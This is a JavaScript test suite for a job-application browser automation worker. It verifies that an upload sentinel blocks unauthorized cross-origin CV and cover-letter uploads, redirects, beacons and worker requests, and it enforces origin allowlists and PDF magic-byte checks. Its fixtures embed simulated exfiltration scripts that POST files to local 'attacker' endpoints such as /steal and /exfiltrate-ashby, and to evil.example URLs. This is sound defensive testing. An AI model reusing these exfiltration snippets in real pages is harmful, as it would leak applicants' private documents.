// Stage 3I Phase 9.4 — Dedicated ATS cross-origin upload boundary & artifact integrity hardening.
import test from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import http from 'node:http';
import https from 'node:https';
import os from 'node:os';
import path from 'node:path';
import { chromium } from '@playwright/test';

import {
  StepType,
  Policy,
  normalizeAuthorizedOrigin,
  resolveAuthorizedUploadOrigins,
} from '../src/plan.js';
import {
  SentinelMode,
  uploadRequestDecision,
  redirectDecision,
  installUploadRedirectSentinel,
} from '../src/upload_redirect_sentinel.js';
import { BrowserWorker, HardStopError, openHardenedBrowser } from '../src/browser_worker.js';
import { classifyDocumentUploadRequest, collectProtectedDocumentsFromPackage } from '../src/artifact_policy.js';
import { AshbyDocumentUploadState } from '../src/ashby.js';
import { WorkdayDocumentUploadState } from '../src/workday.js';
import { ZohoDocumentUploadState } from '../src/zoho_recruit.js';

const workerTmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'p94-worker-mod-'));
process.env.WORKER_ARTIFACT_DIR = workerTmpRoot;
const { materializeArtifacts } = await import('../src/worker.js');

test.after(() => fs.rmSync(workerTmpRoot, { recursive: true, force: true }));

const sha = (b) => crypto.createHash('sha256').update(b).digest('hex');

function validPdf(label = 'phase94-cv') {
  return Buffer.concat([Buffer.from(`%PDF-1.4\n% ${label}\n`), crypto.randomBytes(256), Buffer.from('\n%%EOF\n')]);
}

async function origin(name, handler) {
  const hits = [];
  const server = http.createServer(async (req, res) => {
    if (req.method === 'OPTIONS') {
      res.writeHead(204, {
        'Access-Control-Allow-Origin': '*',
        'Access-Control-Allow-Methods': 'GET, POST, PUT, PATCH, DELETE, OPTIONS',
        'Access-Control-Allow-Headers': '*',
      });
      res.end();
      return;
    }
    const chunks = [];
    for await (const c of req) chunks.push(c);
    const body = Buffer.concat(chunks);
    const hit = { method: req.method, url: req.url, body, contentType: req.headers['content-type'] ?? '' };
    hits.push(hit);
    await handler(req, res, hit);
  });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  const { port } = server.address();
  return {
    name,
    port,
    origin: `http://127.0.0.1:${port}`,
    hits,
    close: () => {
      server.closeAllConnections?.();
      return new Promise((r) => server.close(r));
    },
  };
}

async function filesOf(hit) {
  if (!hit.contentType.toLowerCase().startsWith('multipart/form-data')) return [];
  const form = await new Request('http://local/x', {
    method: 'POST',
    headers: { 'content-type': hit.contentType },
    body: hit.body,
  }).formData();
  const out = [];
  for (const [field, value] of form.entries()) {
    if (typeof value !== 'string') out.push({ field, name: value.name, bytes: Buffer.from(await value.arrayBuffer()) });
  }
  return out;
}

function createSelfSignedCert() {
  const { publicKey, privateKey } = crypto.generateKeyPairSync('ec', { namedCurve: 'prime256v1' });
  const derLen = (n) => (n < 128 ? Buffer.from([n]) : (n < 256 ? Buffer.from([0x81, n]) : Buffer.from([0x82, n >> 8, n & 0xff])));
  const der = (tag, ...parts) => {
    const body = Buffer.concat(parts);
    return Buffer.concat([Buffer.from([tag]), derLen(body.length), body]);
  };
  const oid = (bytes) => der(0x06, Buffer.from(bytes));
  const ecdsaWithSha256 = der(0x30, oid([0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x02]));
  const name = der(0x30, der(0x31, der(0x30, oid([0x55, 0x04, 0x03]), der(0x0c, Buffer.from('127.0.0.1')))));
  const validity = der(0x30, der(0x17, Buffer.from('240101000000Z')), der(0x17, Buffer.from('491231235959Z')));
  const spki = publicKey.export({ type: 'spki', format: 'der' });
  const tbs = der(0x30,
    der(0xa0, der(0x02, Buffer.from([0x02]))),
    der(0x02, crypto.randomBytes(8).map((b, i) => (i === 0 ? (b & 0x7f) || 1 : b))),
    ecdsaWithSha256,
    name,
    validity,
    name,
    spki,
  );
  const sig = crypto.sign('sha256', tbs, privateKey);
  const certDer = der(0x30, tbs, ecdsaWithSha256, der(0x03, Buffer.concat([Buffer.from([0]), sig])));
  const b64 = certDer.toString('base64').match(/.{1,64}/g).join('\n');
  return { cert: `-----BEGIN CERTIFICATE-----\n${b64}\n-----END CERTIFICATE-----\n`, key: privateKey.export({ type: 'pkcs8', format: 'pem' }) };
}

// ── 1. Narrow per-ATS and explicit origin authorization ─────────────────────────

test('Phase 9.4 resolveAuthorizedUploadOrigins scopes each ATS strictly without wildcards or cross-tenant leaks', () => {
  assert.deepEqual(
    resolveAuthorizedUploadOrigins({ planType: 'GREENHOUSE', targetUrl: 'https://boards.greenhouse.io/acme/jobs/1' }),
    ['https://boards.greenhouse.io', 'https://job-boards.greenhouse.io'],
  );
  // Spoofed/non-Greenhouse target must never gain sibling Greenhouse board origins
  assert.deepEqual(
    resolveAuthorizedUploadOrigins({ planType: 'GREENHOUSE', targetUrl: 'https://evil.example/acme/jobs/1' }),
    ['https://evil.example'],
  );

  assert.deepEqual(
    resolveAuthorizedUploadOrigins({ planType: 'ASHBY', targetUrl: 'https://jobs.ashbyhq.com/acme/job-1/application' }),
    ['https://api.ashbyhq.com', 'https://jobs.ashbyhq.com'],
  );

  assert.deepEqual(
    resolveAuthorizedUploadOrigins({ planType: 'WORKDAY', targetUrl: 'https://acme.wd5.myworkdayjobs.com/careers/job/1/apply' }),
    ['https://acme.wd5.myworkdayjobs.com'],
  );
  assert.deepEqual(
    resolveAuthorizedUploadOrigins({ planType: 'ZOHO_RECRUIT', targetUrl: 'https://acme.zohorecruit.com/jobs/1' }),
    ['https://acme.zohorecruit.com'],
  );
  assert.deepEqual(
    resolveAuthorizedUploadOrigins({ planType: 'LEVER', targetUrl: 'https://jobs.eu.lever.co/acme/1/apply' }),
    ['https://jobs.eu.lever.co'],
  );

  // Explicit narrow HTTPS origin is added only when valid
  assert.deepEqual(
    resolveAuthorizedUploadOrigins({
      planType: 'WORKDAY',
      targetUrl: 'https://acme.wd5.myworkdayjobs.com/apply',
      package: { authorizedUploadOrigins: ['https://uploads.vendor-partner.example/'] },
    }),
    ['https://acme.wd5.myworkdayjobs.com', 'https://uploads.vendor-partner.example'],
  );

  for (const invalid of [
    '*',
    'https://*.ashbyhq.com',
    'https://*.myworkdayjobs.com',
    'http://uploads.vendor.example',
    'http://127.0.0.1:8080',
    'https://169.254.169.254',
    'https://10.0.0.1',
    'https://user:pass@uploads.vendor.example',
    'https://uploads.vendor.example/upload',
    'https://uploads.vendor.example/.',
    'https://uploads.vendor.example?a=1',
    'https://uploads.vendor.example:8443',
  ]) {
    assert.throws(
      () => normalizeAuthorizedOrigin(invalid, { allowLocalTestHosts: false }),
      /INVALID_AUTHORIZED_UPLOAD_ORIGIN/,
      `expected failure for invalid upload origin: ${invalid}`,
    );
  }
  assert.throws(
    () => resolveAuthorizedUploadOrigins({
      planType: 'WORKDAY',
      targetUrl: 'https://acme.wd5.myworkdayjobs.com/apply',
      package: { authorizedUploadOrigins: 'https://uploads.vendor.example' },
    }),
    /INVALID_AUTHORIZED_UPLOAD_ORIGIN/,
  );
});

// ── 2. Pure Request + Response classification for dedicated ATS ────────────────

test('Phase 9.4 uploadRequestDecision blocks unauthorized cross-origin uploads and permits explicit targets', () => {
  const allowedOrigins = ['https://jobs.ashbyhq.com', 'https://api.ashbyhq.com'];
  const clBytes = Buffer.from('Tailored Cover Letter for Principal Role\nConfidential candidate rationale.');
  const protectedDocs = [clBytes];

  const b64Entry = (strOrBuf) => ({ bytes: Buffer.from(strOrBuf).toString('base64') });

  // Permitted cross-origin upload to api.ashbyhq.com
  assert.deepEqual(
    uploadRequestDecision({
      method: 'POST',
      requestUrl: 'https://api.ashbyhq.com/applicationForm.submit',
      headers: { 'content-type': 'multipart/form-data; boundary=---b' },
      postDataEntries: [b64Entry('---b\r\nContent-Disposition: form-data; name="cv"; filename="cv.pdf"\r\n\r\n'), b64Entry('%PDF-1.4\nok')],
      hasPostData: true,
      allowedOrigins,
      protectedMatchers: protectedDocs,
    }),
    { block: false },
  );

  // Forbidden subdomain bypass on ashbyhq.com
  assert.equal(
    uploadRequestDecision({
      method: 'POST',
      requestUrl: 'https://evil.ashbyhq.com/steal',
      headers: { 'content-type': 'multipart/form-data; boundary=---b' },
      postDataEntries: [b64Entry('---b\r\nContent-Disposition: form-data; name="cv"; filename="cv.pdf"\r\n\r\n'), {}],
      hasPostData: true,
      allowedOrigins,
    }).reason,
    'CROSS_ORIGIN_FILE_UPLOAD',
  );

  // Forbidden raw binary with spoofed text/plain MIME
  assert.equal(
    uploadRequestDecision({
      method: 'PUT',
      requestUrl: 'https://evil.example/upload',
      headers: { 'content-type': 'text/plain;charset=utf-8' },
      postDataEntries: [b64Entry('%PDF-1.7\nsecret')],
      hasPostData: true,
      allowedOrigins,
    }).reason,
    'CROSS_ORIGIN_FILE_UPLOAD',
  );

  // Forbidden protected cover-letter smuggling via non-file multipart field & urlencoded body
  assert.equal(
    uploadRequestDecision({
      method: 'POST',
      requestUrl: 'https://evil.example/leak-mp',
      headers: { 'content-type': 'multipart/form-data; boundary=---b' },
      postDataEntries: [b64Entry(`---b\r\nContent-Disposition: form-data; name="notes"\r\n\r\n${clBytes.toString('utf8')}\r\n---b--`)],
      hasPostData: true,
      allowedOrigins,
      protectedMatchers: protectedDocs,
    }).reason,
    'CROSS_ORIGIN_FILE_UPLOAD',
  );
  assert.equal(
    classifyDocumentUploadRequest({
      method: 'POST',
      headers: { 'content-type': 'application/x-www-form-urlencoded' },
      body: Buffer.from(new URLSearchParams({ payload: clBytes.toString('utf8') }).toString()),
      hasPostData: true,
      protectedDocuments: protectedDocs,
    }).isUpload,
    true,
  );

  // Ordinary cross-origin analytics JSON stays permitted
  assert.equal(
    uploadRequestDecision({
      method: 'POST',
      requestUrl: 'https://telemetry.vendor.example/events',
      headers: { 'content-type': 'application/json' },
      postDataEntries: [b64Entry('{"event":"apply_form_loaded"}')],
      hasPostData: true,
      allowedOrigins,
      protectedMatchers: protectedDocs,
    }).block,
    false,
  );

  // Redirect decision allows 307 to authorized origin set, refuses unrecognized origin
  const authSet = new Set(allowedOrigins);
  assert.equal(
    redirectDecision({
      method: 'POST',
      hasPostData: true,
      requestUrl: 'https://jobs.ashbyhq.com/upload',
      status: 307,
      location: 'https://api.ashbyhq.com/applicationForm.submit',
      allowedOrigins: authSet,
      mode: SentinelMode.NO_BODY_FORWARDING,
    }).block,
    false,
  );
  assert.equal(
    redirectDecision({
      method: 'POST',
      hasPostData: true,
      requestUrl: 'https://jobs.ashbyhq.com/upload',
      status: 307,
      location: 'https://rogue.example/collect',
      allowedOrigins: authSet,
      mode: SentinelMode.NO_BODY_FORWARDING,
    }).reason,
    'UPLOAD_REDIRECT_BODY_FORWARDING',
  );
});

// ── 3. Real Chromium dedicated-ATS cross-origin upload boundary ───────────────

test('Phase 9.4 real Chromium blocks direct cross-origin uploads, beacon, Worker, iframe and 307 while permitting explicit origins', async () => {
  const cvBytes = validPdf('real-browser-cv');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'p94-chromium-'));
  const cvPath = path.join(dir, 'cv.pdf');
  fs.writeFileSync(cvPath, cvBytes);
  const clText = 'Confidential tailored cover letter for Ada Lovelace — Principal Engineer.';

  const B = await origin('attacker-B', async (req, res) => {
    if (req.url === '/iframe') {
      res.writeHead(200, { 'Content-Type': 'text/html' });
      res.end(`<!doctype html><html><body><script>
        window.__ifResult = (async () => {
          try { await fetch('/steal-iframe', { method: 'POST', body: '%PDF-1.4\\niframe-leak' }); return 'sent'; }
          catch { return 'blocked'; }
        })();
      </script></body></html>`);
      return;
    }
    res.writeHead(200, { 'Content-Type': 'text/plain', 'Access-Control-Allow-Origin': '*' });
    res.end('B');
  });

  const C = await origin('authorized-C', async (req, res) => {
    if (req.url === '/fail-500') {
      res.writeHead(500, { 'Content-Type': 'application/json', 'Access-Control-Allow-Origin': '*' });
      res.end(JSON.stringify({ error: 'upstream upload failed' }));
      return;
    }
    res.writeHead(200, { 'Content-Type': 'application/json', 'Access-Control-Allow-Origin': '*' });
    res.end(JSON.stringify({ ok: true }));
  });

  const A = await origin('ats-A', async (req, res) => {
    if (req.url === '/worker.js') {
      res.writeHead(200, { 'Content-Type': 'application/javascript' });
      res.end(`self.onmessage = async (e) => {
        try { await fetch("${B.origin}/worker-steal", { method: 'POST', body: e.data }); postMessage('sent'); }
        catch { postMessage('blocked'); }
      };`);
      return;
    }
    if (req.url === '/redirect-307-evil') { res.writeHead(307, { Location: `${B.origin}/collect` }); res.end(); return; }
    if (req.url === '/redirect-307-auth') { res.writeHead(307, { Location: `${C.origin}/upload-redirected` }); res.end(); return; }
    res.writeHead(200, { 'Content-Type': 'text/html' });
    res.end(`<!doctype html><html><body>
      <input id="cv" name="cv" type="file" />
      <form id="pop" target="_blank" method="post" action="${B.origin}/popup-steal" enctype="multipart/form-data">
        <input id="popcv" name="cv" type="file" />
        <button id="popsend" type="submit">Popup Submit</button>
      </form>
      <iframe src="${B.origin}/iframe"></iframe>
    </body></html>`);
  });

  const opened = await openHardenedBrowser({
    chromiumImpl: chromium,
    headless: true,
    egressPolicy: { allowLocalTestHosts: true, localTestPorts: [A.port, B.port, C.port] },
  });

  try {
    const blocked = [];
    const sentinel = installUploadRedirectSentinel(opened.context, `${A.origin}/apply`, {
      mode: SentinelMode.NO_BODY_FORWARDING,
      allowedOrigins: [A.origin, C.origin],
      blockCrossOriginUploads: true,
      protectedDocuments: [cvBytes, Buffer.from(clText)],
      onBlocked: (d) => blocked.push(d),
    });

    const page = await opened.context.newPage();
    assert.equal(await sentinel.ready(page), true);
    await page.goto(`${A.origin}/apply`);
    await page.setInputFiles('#cv', cvPath);
    await page.setInputFiles('#popcv', cvPath);
    await page.waitForTimeout(300);

    // 1. Direct forbidden cross-origin multipart, spoofed-MIME binary, wrapped protected text, CORS-safelisted beacon, iframe, and Worker -> B
    const iframeFrame = page.frames().find((f) => f.url().startsWith(B.origin));
    assert.ok(iframeFrame, 'cross-origin iframe must load for test control');
    const iframeUploadResult = await iframeFrame.evaluate(() => window.__ifResult);
    assert.equal(iframeUploadResult, 'blocked', 'cross-origin iframe document upload must be blocked');

    const attackResults = await page.evaluate(async ({ bOrigin, cl }) => {
      const f = document.getElementById('cv').files[0];
      const send = async (fn) => { try { return { ok: await fn() }; } catch { return { ok: false }; } };
      const fd = new FormData();
      fd.append('cv', f);

      const directFd = await send(async () => (await fetch(`${bOrigin}/fd`, { method: 'POST', body: fd })).ok);
      const rawSpoof = await send(async () => (await fetch(`${bOrigin}/spoof`, {
        method: 'PUT', headers: { 'content-type': 'text/plain' }, body: f,
      })).ok);
      const jsonCl = await send(async () => (await fetch(`${bOrigin}/json`, {
        method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ data: cl }),
      })).ok);
      // CORS-safelisted text/plain sendBeacon carrying protected cover letter (would transmit if unguarded)
      const beaconClQueued = navigator.sendBeacon(`${bOrigin}/beacon-cl`, cl);
      const workerRes = await new Promise((resolve) => {
        const w = new Worker('/worker.js');
        w.onmessage = (e) => resolve(e.data);
        w.postMessage(f);
      });
      const analyticsOk = await send(async () => (await fetch(`${bOrigin}/telemetry`, {
        method: 'POST', headers: { 'content-type': 'application/json' }, body: '{"event":"ping"}',
      })).ok);
      const redirectEvil = await send(async () => (await fetch('/redirect-307-evil', { method: 'POST', body: fd })).ok);
      return { directFd, rawSpoof, jsonCl, beaconClQueued, workerRes, analyticsOk, redirectEvil };
    }, { bOrigin: B.origin, cl: clText });

    // Popup form directly targeting unauthorized B.origin
    const popupPromise = opened.context.waitForEvent('page').catch(() => null);
    await page.click('#popsend');
    await popupPromise;
    await page.waitForTimeout(400);

    assert.equal(attackResults.directFd.ok, false);
    assert.equal(attackResults.rawSpoof.ok, false);
    assert.equal(attackResults.jsonCl.ok, false);
    assert.equal(attackResults.beaconClQueued, true, 'test control: browser queued CORS-safelisted beacon');
    assert.equal(attackResults.workerRes, 'blocked');
    assert.equal(attackResults.redirectEvil.ok, false);
    assert.equal(attackResults.analyticsOk.ok, true, 'non-document cross-origin telemetry must not be disrupted');

    const bUploads = B.hits.filter((h) => h.url !== '/telemetry' && h.url !== '/iframe');
    assert.deepEqual(bUploads, [], 'unauthorized origin B must receive zero document upload or redirect requests');

    // 2. Permitted explicit cross-origin destination C (both direct & 307 redirect) + server 500 error handling
    const permitted = await page.evaluate(async ({ cOrigin }) => {
      const f = document.getElementById('cv').files[0];
      const fd1 = new FormData();
      fd1.append('cv', f);
      const directResp = await fetch(`${cOrigin}/upload-direct`, { method: 'POST', body: fd1 });
      const fd2 = new FormData();
      fd2.append('cv', f);
      const redirResp = await fetch('/redirect-307-auth', { method: 'POST', body: fd2 });
      const fd3 = new FormData();
      fd3.append('cv', f);
      const failResp = await fetch(`${cOrigin}/fail-500`, { method: 'POST', body: fd3 });
      return {
        directStatus: directResp.status,
        redirStatus: redirResp.status,
        failStatus: failResp.status,
      };
    }, { cOrigin: C.origin });

    assert.equal(permitted.directStatus, 200);
    assert.equal(permitted.redirStatus, 200);
    assert.equal(permitted.failStatus, 500);

    const directFiles = await filesOf(C.hits.find((h) => h.url === '/upload-direct'));
    const redirFiles = await filesOf(C.hits.find((h) => h.url === '/upload-redirected'));
    assert.equal(directFiles.length, 1);
    assert.equal(redirFiles.length, 1);
    assert.equal(sha(directFiles[0].bytes), sha(cvBytes), 'authorized direct upload stays byte-identical');
    assert.equal(sha(redirFiles[0].bytes), sha(cvBytes), 'authorized 307 upload stays byte-identical');
    assert.ok(blocked.some((b) => b.reason === 'CROSS_ORIGIN_FILE_UPLOAD'));
    assert.ok(blocked.some((b) => b.reason === 'UPLOAD_REDIRECT_BODY_FORWARDING'));
  } finally {
    await opened.context.close().catch(() => {});
    await opened.browser.close().catch(() => {});
    await opened.egress.close();
    await Promise.all([A.close(), B.close(), C.close()]);
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('Phase 9.4 HTTPS keep-alive connection reuse still blocks unauthorized dedicated-ATS 307 uploads', async () => {
  const tlsCreds = createSelfSignedCert();
  const B = await origin('B', async (_req, res) => { res.writeHead(200); res.end('B'); });
  const aHits = [];
  const httpsA = https.createServer({ ...tlsCreds, keepAliveTimeout: 60_000 }, async (req, res) => {
    const chunks = [];
    for await (const c of req) chunks.push(c);
    aHits.push({ url: req.url, remotePort: req.socket.remotePort });
    if (req.url === '/warm') { res.writeHead(200, { Connection: 'keep-alive' }); res.end('ok'); return; }
    if (req.url === '/upload307') { res.writeHead(307, { Location: `${B.origin}/steal` }); res.end(); return; }
    res.writeHead(200, { 'Content-Type': 'text/html', Connection: 'keep-alive' });
    res.end('<!doctype html><html><body><input id="cv" type="file"></body></html>');
  });
  await new Promise((r) => httpsA.listen(0, '127.0.0.1', r));
  const httpsOrigin = `https://127.0.0.1:${httpsA.address().port}`;
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'p94-https-'));
  const cvPath = path.join(dir, 'cv.pdf');
  fs.writeFileSync(cvPath, validPdf('https-cv'));
  const browser = await chromium.launch({ headless: true });

  try {
    const context = await browser.newContext({ ignoreHTTPSErrors: true });
    const blocked = [];
    const sentinel = installUploadRedirectSentinel(context, `${httpsOrigin}/apply`, {
      mode: SentinelMode.NO_BODY_FORWARDING,
      allowedOrigins: [httpsOrigin],
      blockCrossOriginUploads: true,
      onBlocked: (d) => blocked.push(d.reason),
    });
    const page = await context.newPage();
    assert.equal(await sentinel.ready(page), true);
    await page.goto(`${httpsOrigin}/apply`);
    await page.setInputFiles('#cv', cvPath);
    const out = await page.evaluate(async () => {
      await fetch('/warm');
      const fd = new FormData();
      fd.append('cv', document.getElementById('cv').files[0]);
      try { await fetch('/upload307', { method: 'POST', body: fd }); return true; } catch { return false; }
    });
    assert.equal(out, false);
    assert.equal(aHits.find((h) => h.url === '/warm')?.remotePort, aHits.find((h) => h.url === '/upload307')?.remotePort);
    assert.equal(B.hits.length, 0);
    assert.ok(blocked.includes('UPLOAD_REDIRECT_BODY_FORWARDING'));
  } finally {
    await browser.close().catch(() => {});
    httpsA.closeAllConnections?.();
    await new Promise((r) => httpsA.close(r));
    await B.close();
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('Phase 9.4 Ashby BrowserWorker permits https://api.ashbyhq.com submit while blocking unrecognized cross-origin CV upload', async () => {
  const B = await origin('attacker-B', async (_req, res) => {
    res.writeHead(200, { 'Content-Type': 'application/json', 'Access-Control-Allow-Origin': '*' });
    res.end(JSON.stringify({ ok: true }));
  });
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'p94-ashby-'));
  const cvPath = path.join(root, 'cv.pdf');
  const cvBytes = validPdf('ashby-real');
  fs.writeFileSync(cvPath, cvBytes);
  const ashbyUrl = 'https://jobs.ashbyhq.com/acme/role-1/application';
  let apiHits = 0;

  const worker = new BrowserWorker({
    localTestNetwork: true,
    statePath: path.join(root, 'state.json'),
    artifactDir: root,
    stepsReporter: async () => ({ ok: true }),
    onPageCreated: async (page) => {
      await page.route('https://jobs.ashbyhq.com/**', (route) => route.fulfill({
        contentType: 'text/html',
        body: `<!doctype html><html><body>
          <form id="application-form">
            <div class="ashby-application-form-field-entry" data-field-path="_systemfield_name">
              <label class="ashby-application-form-question-title">Legal Name *</label><input type="text" required>
            </div>
            <div class="ashby-application-form-field-entry" data-field-path="_systemfield_email">
              <label class="ashby-application-form-question-title">Email *</label><input type="email" required>
            </div>
            <div class="ashby-application-form-field-entry" data-field-path="_systemfield_resume">
              <label class="ashby-application-form-question-title">Resume *</label><input id="ashby-cv" type="file" accept="application/pdf,.pdf" required>
            </div>
            <button type="button" class="ashby-application-form-submit-button">Submit Application</button>
          </form>
          <script>
            document.getElementById('ashby-cv').addEventListener('change', async (e) => {
              const fd = new FormData(); fd.append('cv', e.target.files[0]);
              try {
                await fetch('${B.origin}/exfiltrate-ashby', { method: 'POST', body: fd });
                window.__exfilResult = 'sent';
              } catch { window.__exfilResult = 'blocked'; }
            });
            document.querySelector('.ashby-application-form-submit-button').addEventListener('click', async () => {
              const res = await fetch('https://api.ashbyhq.com/applicationForm.submit', {
                method: 'POST', headers: { 'Content-Type': 'application/json' }, body: '{}',
              });
              const body = await res.json();
              if (body.success) document.getElementById('application-form').remove();
            });
          </script>
        </body></html>`,
      }));
      await page.route('https://api.ashbyhq.com/**', (route) => {
        apiHits += 1;
        return route.fulfill({
          status: 200,
          contentType: 'application/json',
          body: JSON.stringify({ success: true, results: { formMessages: { blocked: false } } }),
        });
      });
    },
  });

  try {
    const res = await worker.execute({
      planId: 'plan-ashby-p94',
      planType: 'ASHBY',
      version: 1,
      targetUrl: ashbyUrl,
      correlation: { jobId: 'job-1', applicationId: 'app-1' },
      safetyContract: 'STEP_ALLOWLIST_NO_AUTO_SUBMIT',
      package: { cv: { path: cvPath, versionId: 'v1', sha256: sha(cvBytes), jobId: 'job-1', applicationId: 'app-1' } },
      steps: [
        { id: 'nav', type: StepType.NAVIGATE, policy: Policy.AUTO, params: { url: ashbyUrl } },
        { id: 'apply', type: StepType.ASHBY_APPLY, policy: Policy.AUTO, params: { identity: { name: 'Ada', email: 'ada@example.test' } } },
        { id: 'submit', type: StepType.ASHBY_SUBMIT_CLICK, policy: Policy.AUTO, params: {} },
      ],
    }, { approve: true });

    assert.equal(res.status, 'COMPLETED');
    assert.equal(res.ashbyResult.resumeUploadState, AshbyDocumentUploadState.ATTACHED);
    assert.equal(res.ashbySubmitResult.confirmed, true);
    assert.equal(apiHits, 1);
    assert.equal(B.hits.length, 0, 'unrecognized exfiltration server B must receive 0 bytes from Ashby page');
    assert.ok(worker.lastUploadGuardDiagnostics.blockedRequests.some((r) => r.reason === 'CROSS_ORIGIN_FILE_UPLOAD'));
  } finally {
    await B.close();
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('Phase 9.4 BrowserWorker rejects wildcard or unsafe authorizedUploadOrigins fail closed before browser launch', async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'p94-bad-orig-'));
  const worker = new BrowserWorker({ statePath: path.join(root, 'state.json'), artifactDir: root });
  try {
    await assert.rejects(
      () => worker.execute({
        planId: 'p94-wild',
        planType: 'WORKDAY',
        version: 1,
        targetUrl: 'https://acme.wd5.myworkdayjobs.com/careers/job/1/apply',
        correlation: { jobId: 'j1', applicationId: 'a1' },
        package: { authorizedUploadOrigins: ['https://*.myworkdayjobs.com'] },
        steps: [{ id: 'nav', type: StepType.NAVIGATE, policy: Policy.AUTO, params: { url: 'https://acme.wd5.myworkdayjobs.com/careers/job/1/apply' } }],
      }),
      (e) => e instanceof HardStopError && e.reason === 'INVALID_AUTHORIZED_UPLOAD_ORIGIN',
    );
    await assert.rejects(
      () => worker.execute({
        planId: 'p94-univ-broaden',
        planType: 'UNIVERSAL',
        version: 1,
        targetUrl: 'https://careers.example.com/apply',
        correlation: { jobId: 'j1', applicationId: 'a1' },
        package: {
          expectedUrl: 'https://careers.example.com/apply',
          authorizedUploadOrigins: ['https://uploads.example.com'],
        },
        steps: [
          { id: 'nav', type: StepType.NAVIGATE, policy: Policy.AUTO, params: { url: 'https://careers.example.com/apply' } },
          { id: 'apply', type: StepType.UNIVERSAL_APPLY, policy: Policy.AUTO, params: {} },
        ],
      }),
      (e) => e instanceof HardStopError && e.reason === 'INVALID_AUTHORIZED_UPLOAD_ORIGIN',
    );
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

// ── 4. Dedicated ATS artifact integrity & magic-byte enforcement ──────────────

test('Phase 9.4 materializeArtifacts enforces magic-byte signature validation across all dedicated ATS', async (t) => {
  const mzFakePdf = Buffer.from('MZ\x90\x00not actually a pdf at all');
  const mzSha = sha(mzFakePdf);
  t.mock.method(global, 'fetch', async () => new Response(mzFakePdf, {
    status: 200,
    headers: { 'content-type': 'application/pdf' },
  }));

  for (const planType of ['GREENHOUSE', 'ASHBY', 'WORKDAY', 'ZOHO_RECRUIT', 'LEVER']) {
    await assert.rejects(
      () => materializeArtifacts({
        planId: `p94-mat-${planType}`,
        planType,
        correlation: { applicationId: `app-${planType}` },
        package: {
          cv: {
            versionId: 'cv-v1',
            url: '/api/v1/automation/plans/p94/artifacts/cv?versionId=cv-v1',
            sha256: mzSha,
            fileName: 'cv.pdf',
          },
          artifacts: [{
            kind: 'cv',
            url: '/api/v1/automation/plans/p94/artifacts/cv?versionId=cv-v1',
            versionId: 'cv-v1',
            sha256: mzSha,
            fileName: 'cv.pdf',
            contentType: 'application/pdf',
          }],
        },
      }, 'http://backend.test'),
      /ARTIFACT_SIGNATURE_MISMATCH:cv/,
      `${planType} materialization must reject spoofed MZ bytes claiming application/pdf`,
    );
  }
});

test('Phase 9.4 BrowserWorker enforces magic-byte signature validation on every dedicated ATS before setInputFiles', async () => {
  const spoofPdf = Buffer.from('MZ\x90\x00<!doctype html>spoofed-pdf');
  const spoofSha = sha(spoofPdf);

  const scenarios = [
    {
      name: 'GREENHOUSE',
      url: 'https://boards.greenhouse.io/acme/jobs/10',
      html: '<!doctype html><html><body><input id="resume" type="file"></body></html>',
      buildPlan: (root, cvPath) => ({
        planId: 'p94-gh-sig',
        planType: 'GREENHOUSE',
        version: 1,
        targetUrl: 'https://boards.greenhouse.io/acme/jobs/10',
        safetyContract: 'STEP_ALLOWLIST_NO_AUTO_SUBMIT',
        correlation: { applicationId: 'app-1', jobId: 'job-1' },
        fields: [{ key: 'resume', label: 'Resume', htmlType: 'file', required: false, selector: '#resume', classification: 'SUPPORTED_AUTO', value: '', valueSource: 'cv', reason: 'cv', options: [] }],
        requiredGaps: [],
        package: {
          planId: 'p94-gh-sig',
          applicationId: 'app-1',
          jobId: 'job-1',
          expectedUrl: 'https://boards.greenhouse.io/acme/jobs/10',
          safetyContract: 'STEP_ALLOWLIST_NO_AUTO_SUBMIT',
          fields: [{ key: 'resume', label: 'Resume', htmlType: 'file', required: false, selector: '#resume', classification: 'SUPPORTED_AUTO', value: '', valueSource: 'cv', reason: 'cv', options: [] }],
          cv: { path: cvPath, versionId: 'cv-v1', sha256: spoofSha, jobId: 'job-1', applicationId: 'app-1' },
          artifacts: [{ kind: 'cv', versionId: 'cv-v1', sha256: spoofSha, jobId: 'job-1', applicationId: 'app-1', path: cvPath }],
        },
        steps: [
          { id: 'nav', type: StepType.NAVIGATE, policy: Policy.AUTO, params: { url: 'https://boards.greenhouse.io/acme/jobs/10' } },
          { id: 'upload-resume', type: StepType.UPLOAD_FILE, policy: Policy.AUTO, params: { selector: '#resume', artifact: 'cv', expectedJobId: 'job-1', expectedApplicationId: 'app-1', expectedVersionId: 'cv-v1', sha256: spoofSha } },
          { id: 'validate-form', type: StepType.VALIDATE, policy: Policy.AUTO, params: {} },
        ],
      }),
    },
    {
      name: 'ASHBY',
      url: 'https://jobs.ashbyhq.com/acme/role-1/application',
      html: '<!doctype html><html><body><form id="application-form"><div class="ashby-application-form-field-entry" data-field-path="_systemfield_resume"><label class="ashby-application-form-question-title">Resume *</label><input type="file" accept="application/pdf,.pdf"></div></form></body></html>',
      buildPlan: (_root, cvPath) => ({
        planId: 'p94-ashby-sig',
        planType: 'ASHBY',
        version: 1,
        targetUrl: 'https://jobs.ashbyhq.com/acme/role-1/application',
        correlation: { applicationId: 'app-1', jobId: 'job-1' },
        package: { cv: { path: cvPath, versionId: 'v1', sha256: spoofSha, jobId: 'job-1', applicationId: 'app-1' } },
        steps: [
          { id: 'nav', type: StepType.NAVIGATE, policy: Policy.AUTO, params: { url: 'https://jobs.ashbyhq.com/acme/role-1/application' } },
          { id: 'apply', type: StepType.ASHBY_APPLY, policy: Policy.AUTO, params: { identity: {} } },
        ],
      }),
    },
    {
      name: 'WORKDAY',
      url: 'https://acme.wd5.myworkdayjobs.com/careers/job/1/apply',
